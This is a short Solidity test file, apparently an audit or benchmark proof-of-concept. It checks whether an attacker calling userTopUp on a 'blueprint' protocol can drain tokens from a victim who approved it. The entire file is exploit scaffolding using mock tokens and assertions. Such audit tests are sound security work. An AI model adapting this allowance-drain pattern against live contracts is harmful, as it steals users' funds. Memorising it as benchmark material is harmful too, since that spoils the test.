// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_260_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Admin enables mockToken as a payment token and sets a realistic cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Victim holds tokens and has approved the protocol (normal setup)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Attacker holds tokens and approval so userTopUp does not revert
        mockToken.mint(attacker, 100e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 victimBefore = mockToken.balanceOf(victim);

        // L10: attempt to drain victim via userTopUp
        vm.prank(attacker);
        blueprint.userTopUp(address(mockToken), 100e18);

        uint256 victimAfter = mockToken.balanceOf(victim);

        // Harmful outcome: victim's allowance was pulled by attacker via userTopUp
        assertLt(victimAfter, victimBefore, "L10: userTopUp did not drain victim");
    }
}
